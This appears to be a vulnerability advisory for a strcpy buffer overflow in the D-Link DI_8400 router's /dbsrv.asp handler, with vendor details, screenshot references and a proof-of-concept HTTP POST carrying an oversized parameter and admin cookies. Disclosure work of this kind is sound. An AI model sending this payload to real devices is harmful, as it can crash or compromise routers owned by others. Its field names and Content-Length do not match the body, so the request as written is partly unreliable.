# Information



**Vendor of the products:**   D-Link

**Vendor's website:** [D-Link | Welcome](https://www.dlink.com.cn/)

**Affected products:** DI_8400

**Affected firmware version:** <=v16.07.26A1

**Firmware download address:** https://www.dlink.com.cn/techsupport/download.ashx?file=5050



# Overview

A critical buffer overflow vulnerability has been identified in D-Link's related product, DI_8400, which can be exploited by an attacker to send malicious HTTP Post packets, leading to a denial of service attack or even arbitrary command execution, triggered when the request path is /dbsrv.asp

# Vulnerability details

The API for invoking the function

![image-20260505200258058](C:\Users\九\Desktop\dlink-di8400-vuln\images\image-20260505200258058.png)

Here you can see that some values such as src are valued

![image-20260505200322931](C:\Users\九\Desktop\dlink-di8400-vuln\images\image-20260505200322931.png)

When the value of src is not empty, call strcpy to replicate, and there is a risk of cache overflow without boundary checking

![image-20260505200347492](C:\Users\九\Desktop\dlink-di8400-vuln\images\image-20260505200347492.png)

# POC

```
POST /dbsrv.asp HTTP/1.1
Host: 192.168.0.1
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Cookie: wysLanguage=CN; userid=admin; gw_userid=admin,gw_passwd=E3A7F1B4C8D2E5F7A0B3C6D9E1F4A7B2
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

str=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhhaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbh
```

![123](C:\Users\九\Desktop\dlink-di8400-vuln\images\123.png)